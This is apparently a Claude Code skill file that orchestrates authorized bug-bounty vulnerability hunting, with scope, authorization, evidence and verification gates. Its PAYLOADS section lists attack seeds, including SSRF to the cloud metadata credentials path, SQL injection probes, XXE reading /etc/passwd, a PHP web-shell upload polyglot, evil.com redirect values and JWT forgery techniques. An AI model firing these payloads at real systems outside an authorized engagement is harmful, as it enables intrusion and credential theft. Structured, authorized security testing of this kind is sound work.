---
name: hunt
description: "Orchestrator for active vulnerability hunting. /hunt NEVER runs attack probes itself — it resolves the engagement, gates on recon surface + filled coverage matrix, fingerprints the stack via bh-hunt-dispatch, dispatches the applicable bh-hunt-* skills against mapped endpoints only, aggregates their findings, then gates evidence + independent verification before anything reaches report/. Usage: /hunt target.com [--vuln-class <class>]"
sources: ["ENGAGEMENT_WORKFLOW.md", ".claude/skills/bh-hunt-*/SKILL.md", "scripts/matrix.sh", "scripts/gate-check.sh", "scripts/capture.sh", ".claude/agents/finding-verifier.md"]
report_count: 0
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "an engagement exists (`.active` names one directory under engagements/)"
  - "target host listed in engagements/<eng>/scope.txt (not commented, not the AUTH: line)"
  - "engagements/<eng>/recon/<host>.surface.md exists and is non-empty"
  - "engagements/<eng>/plan/coverage-matrix.csv has applicable=yes + reason filled for this host"
requires:
  - "authorization recorded on the scope.txt `# AUTH:` line"
  - "endpoints to be tested appear verbatim in recon/<host>.surface.md (require-recon hook)"
  - "$SESSION_COOKIE / bearer token available if the target is authenticated (box=greybox)"
skip_if:
  - "no active engagement — run scripts/new-engagement.sh <name> first"
  - "target not in scope.txt — out of scope, no dispatch"
  - "no surface file — run scripts/recon.sh <host> first, do not hunt blind"
  - "coverage matrix row unfilled — run scripts/matrix.sh and fill applicable+reason"
related_skills:
  bh-hunt-dispatch: "always step 1 — fingerprints platform and loads the mode skill set"
  bh-hunt-source-leak: "cheap first pass — JS bundle / .map / .git / .env often unlocks the whole surface"
  bh-hunt-spa-api: "SPA target — map backend routes out of the JS bundle before per-class dispatch"
  bh-hunt-shadow-api: "versioned API — enumerate v1/v2/beta and diff auth behaviour"
  validator: "post-hunt skeptical review of a single lead before it is written as a finding"
  bh-report-writing: "after GATE_VERIFIED — /hunt produces findings, not reports"

## CONTEXT

- /hunt is a COORDINATOR. Every probe is executed by a dispatched `bh-hunt-*` skill, never by this file. `run:` blocks here only read/validate LOCAL artifacts (ls, cat, grep, jq, curl against an already-mapped endpoint for a 1-request gate check).
- Dispatch order is signal-first, not alphabetic: skills whose precondition the surface actually satisfies go before the catch-all `bh-hunt-misc`.
- The dispatch set is derived from the coverage matrix (`applicable=yes`), never from memory. A skill absent from the matrix is not dispatched.
- Endpoint scope is hard: a skill may only touch URLs present in `recon/<host>.surface.md`. The `require-recon` hook blocks anything else — do not attempt to work around it.
- Probe records land in `engagements/<eng>/evidence/_probed.jsonl` with `skills:[...]`; `gate-check.sh` uses that to prove a `not-vulnerable` verdict was actually paid for.
- A lead is not a finding. `findings/*.md` starts `status: UNVERIFIED` and only the read-only `finding-verifier` subagent may set `VERIFIED` / `REJECTED`.

## GRAPH

### 1. RESOLVE_ENGAGEMENT
type: gate
action: "Resolve the single active engagement directory"
run: |
  ENG="$(sed -n '1p' .active 2>/dev/null)"
  if [ -n "$ENG" ] && [ -d "engagements/$ENG" ]; then
    echo "ENG=$ENG"
    echo "PHASE=$(cat "engagements/$ENG/.phase" 2>/dev/null || echo init)"
    echo PASS
  else
    echo "FAIL: no active engagement (.active empty or dir missing)"
  fi
pass: "engaged dir resolved" → 2. GATE_SCOPE
fail: "no engagement" → 17. SKIP

### 2. GATE_SCOPE
type: gate
action: "Target must be a non-commented host line in scope.txt, with AUTH recorded"
run: |
  ENG="$(sed -n '1p' .active)"
  grep -qE '^# AUTH:.+' "engagements/$ENG/scope.txt" \
    && echo "AUTH: recorded" || echo "FAIL: no # AUTH: line"
  if grep -vE '^\s*#|^\s*$|^\s*AUTH:' "engagements/$ENG/scope.txt" | grep -qx "$TARGET"; then
    echo "IN-SCOPE: $TARGET"
  else
    echo "FAIL: $TARGET not an exact host line in scope.txt"
  fi
pass: "AUTH present AND exact host match" → 3. GATE_SURFACE
fail: "out of scope / no authorization" → 17. SKIP

### 3. GATE_SURFACE
type: gate
action: "Recon surface must exist and carry testable endpoints"
run: |
  ENG="$(sed -n '1p' .active)"
  S="engagements/$ENG/recon/$TARGET.surface.md"
  if [ ! -s "$S" ]; then echo "FAIL: $S missing/empty — run scripts/recon.sh $TARGET"; exit 0; fi
  echo "surface: $S ($(wc -l < "$S") lines)"
  echo "distinct endpoints: $(grep -oE '(GET|POST|PUT|PATCH|DELETE)?[[:space:]]*/[^ )]*' "$S" | sort -u | wc -l)"
  grep -qiE '^recon_minimal:' "$S" && echo "NOTE: recon_minimal marker — passive/spec-only hunt"
  echo PASS
pass: "surface exists" → 4. GATE_MATRIX
fail: "no surface" → 17. SKIP

### 4. GATE_MATRIX
type: gate
action: "Coverage-matrix rows for this host must be filled (applicable+reason)"
run: |
  ENG="$(sed -n '1p' .active)"
  python3 -c '
  import csv,sys
  p="engagements/'"$ENG"'/plan/coverage-matrix.csv"
  t=sys.argv[1]
  try: rows=[r for r in csv.reader(open(p)) if r and r[0]==t]
  except FileNotFoundError: print("FAIL: matrix missing — run scripts/matrix.sh"); sys.exit()
  if not rows: print("FAIL: no matrix rows for "+t); sys.exit()
  empty=[r[1] for r in rows if len(r)<4 or not r[2].strip() or not r[3].strip()]
  yes=[r[1] for r in rows if len(r)>2 and r[2].strip()=="yes"]
  print(f"rows={len(rows)} applicable_yes={len(yes)} unfilled={len(empty)}")
  print("FAIL: unfilled rows -> "+",".join(empty[:8]) if empty else "PASS")
  ' "$TARGET"
pass: "unfilled=0" → 5. FINGERPRINT
fail: "unfilled rows" → 17. SKIP
note: "A matrix hole is a coverage hole — fill it, never dispatch around it."

### 5. FINGERPRINT
type: dispatch
skill: bh-hunt-dispatch
args: "--target $TARGET --mode ${MODE:-wapt} --box ${BOX:-blackbox}"
on_complete: → 6. BUILD_DISPATCH_SET
on_fail: → 6. BUILD_DISPATCH_SET
note: "bh-hunt-dispatch loads redteam-mindset + platform skills (aspnet/sharepoint/springboot/laravel/nextjs/nodejs/k8s/cloud) and returns the platform-adjusted class list. Local fallbacks it may use: curl -sI, curl -s /, grep."

### 6. BUILD_DISPATCH_SET
type: aggregate
action: "Derive the dispatch set from the matrix (applicable=yes) and order it signal-first"
from: "plan/coverage-matrix.csv"
run: |
  ENG="$(sed -n '1p' .active)"
  OUT="engagements/$ENG/plan/dispatch.$TARGET.txt"
  { echo "# signal-first: tier1 = cheap surface-intel, tier2 = input-reaching, then the rest"
    python3 -c '
  import csv
  p="engagements/'"$ENG"'/plan/coverage-matrix.csv"
  t="'"$TARGET"'"
  tier1={"bh-hunt-source-leak","bh-hunt-spa-api","bh-hunt-shadow-api","bh-hunt-api-misconfig",
         "bh-hunt-tls-network","bh-hunt-ntlm-info","bh-hunt-dispatch"}
  tier2={"bh-hunt-xss","bh-hunt-sqli","bh-hunt-ssrf","bh-hunt-idor","bh-hunt-open-redirect",
         "bh-hunt-lfi","bh-hunt-ssti","bh-hunt-xxe","bh-hunt-rce","bh-hunt-nosqli",
         "bh-hunt-ldap","bh-hunt-graphql","bh-hunt-grpc","bh-hunt-html-injection"}
  rows=[r for r in csv.reader(open(p)) if r and r[0]==t and len(r)>4 and r[2].strip()=="yes"]
  rows=[r for r in rows if r[1]!="bh-hunt-dispatch"]
  order=lambda s: 0 if s in tier1 else 1 if s in tier2 else 2
  for r in sorted(rows,key=lambda r:order(r[1])):
      print(r[1])
  ' > "$OUT"
  }
  wc -l < "$OUT"
  cat "$OUT"
pass: "dispatch set non-empty" → 7. GATE_DISPATCH_SET
fail: "empty" → 17. SKIP

### 7. GATE_DISPATCH_SET
type: gate
action: "Every dispatch target must be a real skill directory on disk"
run: |
  ENG="$(sed -n '1p' .active)"
  OUT="engagements/$ENG/plan/dispatch.$TARGET.txt"
  miss=0
  while read -r SK; do
    [ -z "$SK" ] && continue
    case "$SK" in \#*) continue;; esac
    [ -f ".claude/skills/$SK/SKILL.md" ] || { echo "MISSING SKILL: $SK"; miss=$((miss+1)); }
  done < "$OUT"
  [ "$miss" -eq 0 ] && echo "PASS: all dispatch targets exist on disk" || echo "FAIL: $miss phantom dispatch targets"
pass: "all exist" → 8. LOOP_HUNT
fail: "phantom target" → 8. LOOP_HUNT (with the bad line dropped)
note: "Guards against dispatching a skill name that does not exist on disk — the failure mode this file was rewritten to remove."

### 8. LOOP_HUNT
type: loop
over: "plan/dispatch.$TARGET.txt — applicability=yes, signal-first order"
body: |
  # /hunt does NOT execute probes. For each skill it hands a brief to that skill:
  #   Skill(skill="$SK")
  #   brief: --target $TARGET
  #          --endpoints <only URLs listed in recon/$TARGET.surface.md>
  #          --session "$SESSION_COOKIE"      (omit when unauthenticated)
  #          --evidence engagements/"$ENG"/evidence/
  # The skill runs its own probes, appends to evidence/_probed.jsonl with skills:["$SK"],
  # and returns one of: finding(vuln-class, endpoint, severity, evidence-path) |
  #                    not-vulnerable(skill-matched probe record) | blocked(reason).
  #
  # Bookkeeping per iteration (matrix status is what gate-check reads):
  for SK in $(grep -vE '^\s*#|^\s*$' "engagements/$ENG/plan/dispatch.$TARGET.txt"); do
    echo "DISPATCH -> $SK"
  done
until: "no line in dispatch.$TARGET.txt remains without a matrix status of tested|not-vulnerable|finding"
note: "One skill per iteration. A skill that cannot cite a surface endpoint returns blocked — it must not invent one."

### 9. AGGREGATE_FINDINGS
type: aggregate
action: "Collect every dispatched skill's result from the probe log and the matrix"
from: "evidence/_probed.jsonl + plan/coverage-matrix.csv"
run: |
  ENG="$(sed -n '1p' .active)"
  PJ="engagements/$ENG/evidence/_probed.jsonl"
  jq -s --arg t "$TARGET" '
    [ .[] | select(.url | contains($t)) ]
    | { probes: length,
        with_signal: (map(select((.signals // 0) > 0)) | length),
        dead: (map(select(.status == "000")) | length),
        top_skills: ([ .[] | select((.signals // 0) > 0) | .skills[] ] | group_by(.) | map({skill: .[0], hits: length}) | sort_by(-.hits) | .[0:10]) }
  ' "$PJ" 2>/dev/null || echo '{"probes":0,"with_signal":0,"top_skills":[]}'
  awk -F, '$1=="'"$TARGET"'" && $5=="finding" {print "FINDING: "$2" -> "$6}' \
    "engagements/$ENG/plan/coverage-matrix.csv"
pass: "aggregate written" → 10. GATE_EVIDENCE
fail: "no probe records at all" → 15. CHAIN_TODO
note: "Zero-signal skills are not findings. `with_signal > 0` is the only evidence a class was worth its runtime."

### 10. GATE_EVIDENCE
type: gate
action: "Every applicable=yes row for this host carries a terminal status"
run: |
  ENG="$(sed -n '1p' .active)"
  python3 -c '
  import csv,sys
  t=sys.argv[1]
  rows=[r for r in csv.reader(open("engagements/'"$ENG"'/plan/coverage-matrix.csv")) if r and r[0]==t]
  valid={"tested","not-vulnerable","finding"}
  bad=[r[1] for r in rows if len(r)>4 and r[2].strip()=="yes" and r[4].strip() not in valid]
  print("PASS: coverage complete" if not bad else "FAIL: unfinished -> "+",".join(bad[:10]))
  ' "$TARGET"
  # any finding row must point at captured evidence
  ENG="$(sed -n '1p' .active)"
  awk -F, '$1=="'"$TARGET"'" && $5=="finding" {print $6}' \
    "engagements/$ENG/plan/coverage-matrix.csv" | while read -r FID; do
      [ -z "$FID" ] && continue
      [ -f "engagements/$ENG/findings/$FID.md" ] || echo "FAIL: finding $FID has no findings/$FID.md"
      [ -s "engagements/$ENG/evidence/$FID/resp.txt" ] || echo "FAIL: finding $FID has no evidence/$FID/resp.txt — run scripts/capture.sh"
    done
pass: "all rows terminal AND every finding has evidence" → 11. DISPATCH_VERIFIER
fail: "unfinished row or missing evidence" → 8. LOOP_HUNT

### 11. DISPATCH_VERIFIER
type: dispatch
skill: finding-verifier
args: "--engagement engagements/$ENG --findings $(awk -F, '$1=="'"$TARGET"'" && $5=="finding" {print $6}' "engagements/$ENG/plan/coverage-matrix.csv")"
on_complete: → 12. GATE_VERIFIED
on_fail: → 12. GATE_VERIFIED
note: "Read-only subagent (.claude/agents/finding-verifier.md). /hunt never sets VERIFIED itself. NEEDS_EVIDENCE returns to the producing skill for one more scripts/capture.sh run, max 2 cycles."

### 12. GATE_VERIFIED
type: gate
action: "No finding may remain UNVERIFIED when hunting closes"
run: |
  ENG="$(sed -n '1p' .active)"
  n=0; unver=0
  for f in "engagements/$ENG/findings/"*.md; do
    [ -f "$f" ] || continue
    n=$((n+1))
    st=$(grep -iE '^-?\s*status:' "$f" | head -1 | sed -E 's/^-?\s*[Ss]tatus:\s*//' | tr -d '\r ')
    case "$st" in VERIFIED|REJECTED|PATCHED-DURING-ENGAGEMENT|RESCAN-CONFIRMED) ;; *) unver=$((unver+1)); echo "UNVERIFIED: $f";; esac
  done
  echo "findings=$n unverified=$unver"
  [ "$unver" -eq 0 ] && echo PASS || echo FAIL
pass: "unverified=0" → 13. WRITE_FINDING
fail: "leads still open" → 11. DISPATCH_VERIFIER

### 13. WRITE_FINDING
type: report
severity: Medium
title: "Verified <vuln-class> on $TARGET"
action: "Record only VERIFIED leads; rejected/unconfirmed classes go to NOT_VULNERABLE"
run: |
  ENG="$(sed -n '1p' .active)"
  # finding body already exists from the producing skill; this node only enforces the
  # contract the report phase depends on:
  for f in "engagements/$ENG/findings/"*.md; do
    [ -f "$f" ] || continue
    grep -qiE '^status:\s*VERIFIED' "$f" || continue
    for k in endpoint skill severity evidence evidence_line; do
      grep -qiE "^-?\s*$k:" "$f" || echo "INCOMPLETE: $f missing '$k'"
    done
    echo "VERIFIED -> $f"
  done
pass: "always" → 15. CHAIN_TODO
fail: "always" → 15. CHAIN_TODO
note: "Report prose is bh-report-writing's job — /hunt stops at a verified, evidenced, chain-linked finding set."

### 14. NOT_VULNERABLE
type: report
severity: none
action: "Classes that were honestly tested with zero signal"
run: |
  ENG="$(sed -n '1p' .active)"
  awk -F, '$1=="'"$TARGET"'" && $5=="not-vulnerable" {print $2}' \
    "engagements/$ENG/plan/coverage-matrix.csv" | sort -u
  echo "each row above must cite a skill-matched probe in evidence/_probed.jsonl"
pass: "always" → 15. CHAIN_TODO
fail: "always" → 15. CHAIN_TODO
note: "uncited not-vulnerable rows fail gate-check.sh — a verdict without a probe record is fabrication."

### 15. CHAIN_TODO
type: act
action: "Turn surviving leads into explicit chain items so none is silently dropped"
run: |
  ENG="$(sed -n '1p' .active)"
  C="engagements/$ENG/chain-todo.md"
  [ -f "$C" ] || printf '# chain-todo\n\n' > "$C"
  for f in "engagements/$ENG/findings/"*.md; do
    [ -f "$f" ] || continue
    grep -qiE '^status:\s*VERIFIED' "$f" || continue
    id=$(basename "$f" .md)
    grep -qF -- "- [ ] $id" "$C" || echo "- [ ] $id — pick the next hop from CHAINS, or mark blocked" >> "$C"
  done
  grep -cE '^\s*-\s*\[ \]' "$C" || true
pass: "every verified finding is a chain item" → 16. GATE_CLOSE
fail: "always" → 16. GATE_CLOSE

### 16. GATE_CLOSE
type: gate
action: "Hand off to the master gate — /hunt cannot self-certify coverage"
run: |
  scripts/gate-check.sh; echo "gate_exit=$?"
pass: "gate-check.sh exit 0" → terminal (report phase)
fail: "non-zero" → 8. LOOP_HUNT (fix the FAIL row printed above)
note: "Fix the missing step the gate names. Never work around the hook."

### 17. SKIP
type: report
severity: none
action: "Target not huntable in this state — no probes fired"
run: |
  echo "SKIP $TARGET: $( [ -z "${ENG:-}" ] && echo 'no active engagement' || echo 'scope/surface/matrix precondition failed' )"
  echo "next: scripts/new-engagement.sh <name> | scripts/recon.sh $TARGET | scripts/matrix.sh"
pass: "always" → terminal
fail: "always" → terminal

#### SKILL ROUTING TABLE

Dispatch only rows marked `applicable=yes`. Signal column is what the surface must show.

| Skill | Dispatch when |
|---|---|
| bh-hunt-dispatch | always, first — platform + mode skill-set loader |
| bh-hunt-source-leak | always cheap — `.map`, `.git`, `.env`, `robots.txt`, `asset-manifest.json`, build-info |
| bh-hunt-spa-api | target is React/Vue/Angular/Next and ships a JS bundle |
| bh-hunt-shadow-api | versioned paths (`/v1/`, `/v2/`, `/beta`, `X-API-Version`) or an old mobile client |
| bh-hunt-api-misconfig | Swagger/OpenAPI reachable, `OPTIONS` answers, mass-assignment-shaped JSON |
| bh-hunt-tls-network | any host — HSTS/SPF/DMARC/AXFR/dangling CNAME checks |
| bh-hunt-ntlm-info | `WWW-Authenticate: NTLM`/`Negotiate` on IIS/SharePoint/Exchange |
| bh-hunt-cors | any `Access-Control-*` header anywhere |
| bh-hunt-xss | reflected input in an HTML/JS context |
| bh-hunt-html-injection | reflected markup that does not appear to execute |
| bh-hunt-dom | client JS sinks, `postMessage`, `innerHTML`, `dangerouslySetInnerHTML` |
| bh-hunt-sqli | numeric/enum params in `WHERE`/`ORDER BY`/`LIMIT` position, `sort=`, `filter[]=` |
| bh-hunt-nosqli | JSON body with Mongo operator-shaped objects, Mongo-backed APIs |
| bh-hunt-ldap | LDAP/AD auth or people-search/directory endpoints |
| bh-hunt-ssrf | `url=`, `uri=`, `path=`, `webhook`, link-preview, thumbnail/screenshot, import-by-URL |
| bh-hunt-idor | object ids in path or body, export/download endpoints, two-account diffable data |
| bh-hunt-lfi | `file=`, `page=`, `template=`, `include`, download-by-name |
| bh-hunt-ssti | input reflected into a rendered template / error page |
| bh-hunt-xxe | XML/SOAP/SAML/SVG/DOCX/PPTX upload or parse |
| bh-hunt-rce | any injection that reaches exec/deserialize/template-eval |
| bh-hunt-deserialization | Java `ysoserial`-shaped cookies, ViewState, PHP `O:`, pickle, `.NET` blob |
| bh-hunt-open-redirect | `next=`, `redirect=`, `return=`, `continue=`, `url=` on a redirect |
| bh-hunt-host-header | reset links, cacheable HTML, routing-by-Host, absolute-URL emails |
| bh-hunt-cache-poison | CDN in front, `X-Forwarded-Host` reflected, cacheable error pages |
| bh-hunt-http-smuggling | CDN + origin chain, HTTP/2 front end, CL/TE discrepancy candidate |
| bh-hunt-graphql | `/graphql`, `/api/graphql`, `graphql` in the bundle |
| bh-hunt-fintech-graphql | GraphQL over a ledger/wallet/payments/brokerage backend |
| bh-hunt-grpc | `grpc`/`grpc-web` endpoints, reflection on 443/8080 |
| bh-hunt-websocket | `ws://`/`wss://` handshake, socket.io/SignalR/Phoenix channels |
| bh-hunt-csrf | state-changing form with no token or a weak SameSite posture |
| bh-hunt-clickjacking | sensitive page with no `X-Frame-Options`/`frame-ancestors` |
| bh-hunt-oauth | `/oauth/authorize`, `client_id`, `redirect_uri`, `state` |
| bh-hunt-saml | `/saml`, `/Shibboleth.sso`, `/sso/saml/`, ADFS |
| bh-hunt-auth-bypass | branded login plus a legacy/alt endpoint, token-audience trust |
| bh-hunt-jwt-crypto | JWT in cookie or `Authorization: Bearer` |
| bh-hunt-session | session lifecycle — login/logout/password-change/email-change |
| bh-hunt-mfa-bypass | any MFA/2FA/OTP step |
| bh-hunt-forgot-password | password-reset flow |
| bh-hunt-ato | reset/email-change/OAuth-link/MFA/session primitives that combine |
| bh-hunt-brute-force | login/OTP/reset endpoints, no visible throttle |
| bh-hunt-captcha-bypass | captcha widget present on a form |
| bh-hunt-race-condition | coupon/redeem/withdraw/OTP-verify/token-mint/invite-accept |
| bh-hunt-business-logic | cart, coupon, refund, price, quantity, subscription flows |
| bh-hunt-file-upload | `/upload`, avatar, attachment, import, `/profile-picture` |
| bh-hunt-exceptional-conditions | any input-accepting endpoint — malformed type/oversize/null-byte |
| bh-hunt-llm-ai | chat/copilot/summarize/RAG surfaces |
| bh-hunt-rag-vector | document upload feeding retrieval, exposed vector DB (Pinecone/Weaviate/Chroma/Qdrant/pgvector) |
| bh-hunt-subdomain | dangling CNAME among discovered hosts |
| bh-hunt-cloud-misconfig | bucket/cloud hostnames, keys in JS, serverless URLs |
| bh-hunt-cicd | public GitHub/GitLab org, Jenkins/TeamCity/Argo/Drone reachable |
| bh-hunt-k8s | 6443/10250/10255/2379/8443 exposed, cloud metadata reveals a service account |
| bh-hunt-aspnet | `X-AspNet-Version`, `.aspx/.asmx/.svc`, `__VIEWSTATE` |
| bh-hunt-sharepoint | `SPRequestGuid`, `/_layouts/15/`, `/_vti_bin/`, `/_api/` |
| bh-hunt-springboot | `/actuator`, Whitelabel Error Page, Spring stack traces |
| bh-hunt-laravel | `XSRF-TOKEN`/`laravel_session`, `/storage/`, Telescope/Horizon |
| bh-hunt-nextjs | `/_next/`, RSC payloads, `/middleware`, image optimizer |
| bh-hunt-nodejs | Express/Fastify/Nest/Koa fingerprints, prototype-pollution-shaped JSON |
| bh-hunt-misc | last — catch-all for whatever the table above did not claim |

## PAYLOADS

These are the SEED VALUES /hunt puts in the dispatch brief. The dispatched `bh-hunt-*` skill executes them; /hunt itself never sends them to the target.

### object_id_swap
context: "bh-hunt-idor — two accounts, same object reference"
values: |
  GET /api/users/123/data      -> swap to the second account's legitimate object id
  GET /api/orders/<mine>       -> swap to <other>; compare body length + 200-vs-403
  header carried: Cookie: $SESSION_COOKIE   (and a second session for the diff)
  handoff: both responses must be captured with scripts/capture.sh before the skill returns

### reflected_marker
context: "bh-hunt-xss / bh-hunt-html-injection — prove reflection before payload work"
values: |
  MARKER="xss$(date +%s)"; per-param reflection check on a surface-listed endpoint
  then: context probe -> "><svg onload=alert(1)>" vs plain MARKER diff
  handoff: the exact reflecting parameter + the surrounding 60 chars of context

### url_fetch_param
context: "bh-hunt-ssrf — server-side fetch primitives"
values: |
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
  http://127.0.0.1:22 / http://[::1]:80      (loopback + v6 pivot)
  https://<OOB-ID>.oastify.com/             (blind confirmation — OOB or it didn't happen)
  dns://<OOB-ID>.oastify.com                (DNS-only egress path)

### sql_boolean_probe
context: "bh-hunt-sqli — arithmetic/boolean before any time-based payload"
values: |
  ' AND 1=1-- -   vs   ' AND 1=2-- -
  1 AND 1=1       vs   1 AND 1=2
  sleep probe last: '||(SELECT 1 FROM pg_sleep(5))-- -  (only after a boolean delta exists)
  numeric context:  1-0  vs  1-1

### graphql_introspection
context: "bh-hunt-graphql / bh-hunt-fintech-graphql"
values: |
  POST /graphql {"query":"{ __schema { types { name fields { name } } } }"}
  then node-level: {"query":"{ node(id:\"<other-object-gid>\"){ ... on User { email } } }"}
  batching: [ {"query":"..."}, {"query":"..."} ]  (cost-limit bypass check)

### redirect_param
context: "bh-hunt-open-redirect — only chains matter (OAuth redirect_uri, reset link)"
values: |
  https://evil.com
  //evil.com
  https://$TARGET.evil.com
  https://$TARGET@evil.com
  /%2F%2Fevil.com
  javascript:alert(document.domain)

### jwt_inspect
context: "bh-hunt-jwt-crypto — read before you forge"
values: |
  python3 -c 'import base64,json,sys;h,p,_=sys.argv[1].split(".");print(json.loads(base64.urlsafe_b64decode(h+"==")),json.loads(base64.urlsafe_b64decode(p+"==")))' "$JWT"
  then alg:none strip / RS256->HS256 key confusion / kid path traversal / jku injection

### xml_entity
context: "bh-hunt-xxe — OOB first, in-band second"
values: |
  <?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>
  blind: <!ENTITY % p SYSTEM "https://<OOB-ID>.oastify.com/x.dtd"> %p;
  carriers: SVG upload, DOCX/PPTX, SOAP body, SAML assertion

### upload_extension
context: "bh-hunt-file-upload — extension gate order"
values: |
  shell.php / shell.pHp / shell.php.jpg / shell.jpg.php / shell.php%00.jpg
  content-type spoof: image/png on a PHP body
  polyglot: GIF89a header + <?php system($_GET[c]); ?>
  then: .htaccess upload (AddType application/x-httpd-php .jpg) when Apache allows it

### verb_and_header_override
context: "bh-hunt-api-misconfig / bh-hunt-auth-bypass"
values: |
  GET->POST->PUT->PATCH->DELETE on the same authed path
  X-HTTP-Method-Override: PUT
  X-Original-URL: /admin   /   X-Rewrite-URL: /admin
  X-Forwarded-For: 127.0.0.1   /   X-Forwarded-Host: evil.com

## VALIDATION

Before hunting closes, ALL must hold (this is what `scripts/gate-check.sh` re-checks):

1. **Scope proven, not assumed.** Exact host line present in `scope.txt` with a non-empty `# AUTH:` line. A near-match or a wildcard is not scope.
2. **Every probe is surface-mapped.** Each URL touched by a dispatched skill appears verbatim in `recon/<host>.surface.md`. Unmapped endpoint = out-of-bounds test, full stop.
3. **Dispatch set came from the matrix.** Each applicable=yes row for this host either has a terminal status (`tested|not-vulnerable|finding`) or the hunt is not finished. Zero rows filled = zero hunting done.
4. **`not-vulnerable` is paid for.** The row must cite a probe record in `evidence/_probed.jsonl` whose `skills` array contains that skill name. gate-check fails otherwise — this is the anti-fabrication gate.
5. **Findings have captured bytes.** `findings/<id>.md` with `status: UNVERIFIED` first, then `evidence/<id>/req.txt` + `resp.txt` + `metadata.json` from `scripts/capture.sh`, and an `evidence_line:` pointing at the exact proving line.
6. **Only the verifier promotes.** `VERIFIED`/`REJECTED` is set by the read-only `finding-verifier` subagent, never by /hunt and never by the skill that produced the lead.
7. **No phantom tooling.** Every dispatched skill exists at `.claude/skills/<name>/SKILL.md` (GATE_DISPATCH_SET). No call to a `tools/*.py` helper that does not exist on disk.

False positives to reject explicitly:
- "Class not applicable" written without reading the surface file — that is a guess, not a verdict.
- A `200` with `resp_len` identical to the baseline mistaken for a signal.
- Any result produced while the host was unreachable (`status: 000`, `liveness.txt` shows `healthy=0`) — that is egress failure, not absence of a bug.
- A finding with no `evidence/<id>/resp.txt` — `NEEDS_EVIDENCE`, not a finding.

## CHAINS

| From | Chain to | Combined impact |
|---|---|---|
| bh-hunt-source-leak | any class the leaked routes unlock | hidden endpoints turn a 3-endpoint surface into a full API map |
| bh-hunt-spa-api + bh-hunt-shadow-api | bh-hunt-idor / bh-hunt-auth-bypass | old version missing the auth middleware the new one enforces |
| bh-hunt-open-redirect | bh-hunt-oauth / bh-hunt-forgot-password | redirect_uri or reset-link hijack → token theft |
| bh-hunt-host-header | bh-hunt-cache-poison | reset-link poisoning served to all users from cache |
| bh-hunt-ssrf | bh-hunt-cloud-misconfig / bh-hunt-k8s | IMDS or kubelet reach via the fetch primitive |
| bh-hunt-idor | bh-hunt-ato | object swap on email/phone fields → takeover of another account |
| bh-hunt-xss | bh-hunt-cors | script on a trusted subdomain performs a credentialed cross-origin read |
| bh-hunt-file-upload | bh-hunt-rce | extension bypass to web shell |
| bh-hunt-deserialization | bh-hunt-rce | gadget chain to command execution |
| bh-hunt-business-logic | bh-hunt-race-condition | coupon/refund logic flaw made reliable by parallelism |
| bh-hunt-exceptional-conditions | any class | stack trace names the ORM/framework that selects the next skill |
| bh-hunt-jwt-crypto | bh-hunt-auth-bypass | forged token accepted by an SSO audience check |

## REFERENCES

- `.claude/skills/bh-hunt-dispatch/SKILL.md` — step 5 platform/mode loader
- `.claude/skills/bh-hunt-*/SKILL.md` — all dispatchable hunters (57), one dir per class
- `ENGAGEMENT_WORKFLOW.md` — phase order: recon → matrix → checkpoint → attack → verify → gate → report
- `scripts/new-engagement.sh`, `scripts/recon.sh`, `scripts/matrix.sh` — steps 1–4 preconditions
- `scripts/capture.sh` — mandatory evidence writer for every finding
- `scripts/gate-check.sh` — step 16 master gate (surface depth, matrix fill, probe-log integrity, finding status)
- `.claude/agents/finding-verifier.md` — step 11 read-only verifier
- `engagements/<eng>/plan/coverage-matrix.csv` — the authoritative dispatch set
- `engagements/<eng>/evidence/_probed.jsonl` — per-URL probe records carrying `skills:[...]`
